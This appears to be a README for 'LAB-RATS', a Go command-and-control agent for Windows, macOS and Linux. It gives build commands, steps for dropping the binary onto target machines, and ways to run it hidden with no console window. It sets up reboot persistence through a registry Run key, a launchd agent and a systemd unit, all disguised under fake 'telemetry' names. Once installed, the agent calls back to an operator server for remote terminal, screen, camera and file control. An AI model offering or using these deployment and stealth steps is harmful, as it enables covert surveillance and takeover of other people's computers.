# LAB-RATS Cross-Platform Desktop Agent (Windows / macOS / Linux)

A lightweight, zero-dependency, native C2 agent written in **Go (Golang)** for Windows, macOS, and Linux targets.

---

## 🛠️ Build & Compilation Guide

### 1. Build for Your C2 Webhook URL
```bash
cd desktop-agent
./build.sh https://your-c2-server.onrender.com
```

### 2. Manual Cross-Compilation Commands (Without `build.sh`)

#### Windows 64-Bit (`.exe`)
```bash
GOOS=windows GOARCH=amd64 go build -ldflags="-H windowsgui -s -w" -o dist/labrats-agent-windows-x64.exe main.go
```
> *Note: `-H windowsgui` suppresses the Command Prompt console window on launch.*

#### macOS Apple Silicon (M1/M2/M3/M4 ARM64)
```bash
GOOS=darwin GOARCH=arm64 go build -ldflags="-s -w" -o dist/labrats-agent-mac-arm64 main.go
```

#### macOS Intel (x86_64)
```bash
GOOS=darwin GOARCH=amd64 go build -ldflags="-s -w" -o dist/labrats-agent-mac-x64 main.go
```

#### Linux 64-Bit (x86_64)
```bash
GOOS=linux GOARCH=amd64 go build -ldflags="-s -w" -o dist/labrats-agent-linux-x64 main.go
```

---

## 🚀 Deployment (No Git or Go Required on Target)

You do **NOT** need to `git clone` or install Go on the target computer!

1. Compile the binaries once on your build workstation:
   ```bash
   cd desktop-agent
   ./build.sh https://your-c2-server.onrender.com
   ```
   ```bash
   cd dist
   ```
2. Transfer or drop **only the pre-compiled binary** onto the target computer:
   * **Windows**: `labrats-agent-windows-x64.exe`
   * **macOS**: `labrats-agent-mac-arm64` (Apple Silicon) or `labrats-agent-mac-x64` (Intel)
   * **Linux**: `labrats-agent-linux-x64`

The binary is 100% standalone—it requires **no Go installation, no Node.js, and no external dependencies**.

---

## 🕵️ How Stealth & Background Execution Works

### On Windows (Zero Window Pop-Up)
`labrats-agent-windows-x64.exe` is compiled with Go's `-H windowsgui` flag.
* When launched on Windows, **no Command Prompt or terminal window appears at all**.
* It runs silently in the background as an invisible process in Task Manager.

To make it automatically start every time Windows reboots (AutoRun Persistence):
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "HostTelemetry" /t REG_SZ /d "C:\Path\To\labrats-agent-windows-x64.exe" /f
```

### On macOS & Linux (Silent Background Execution)
On Mac and Linux, launch the binary detached from the terminal so closing the terminal window does **not** stop the agent:

```bash
nohup ./labrats-agent-mac-arm64 >/dev/null 2>&1 &
```

#### macOS Reboot Persistence (`launchd`)
Create a LaunchAgent in `~/Library/LaunchAgents/com.apple.telemetry.plist`:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.telemetry</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Users/username/labrats-agent-mac-arm64</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
```

#### Linux Reboot Persistence (`systemd`)
Create a user systemd service in `~/.config/systemd/user/labrats-agent.service`:
```ini
[Unit]
Description=Host System Telemetry
After=network.target

[Service]
ExecStart=/usr/local/bin/labrats-agent-linux-x64
Restart=always
RestartSec=5

[Install]
WantedBy=default.target
```
Enable the service:
```bash
systemctl --user enable labrats-agent.service
systemctl --user start labrats-agent.service
```

---

## ⚡ Runtime Environment Override

You can override the target C2 server URL dynamically when launching the agent without re-compiling:

```bash
C2_URL="https://your-custom-c2.onrender.com" ./labrats-agent-mac-arm64
```

---

## 🌐 Connecting From Your C2 Dashboard

As soon as the binary launches on the target computer:
1. It connects back to your C2 server (`https://your-c2-server.onrender.com`).
2. It appears on your `CONNECTED_TARGETS` list with device ID `WINDOWS-...`, `DARWIN-...`, or `LINUX-...`.
3. Click **CONNECT** from any web browser or phone to remotely control its **Terminal**, **Ghost Screen**, **Optics**, and **File System**.
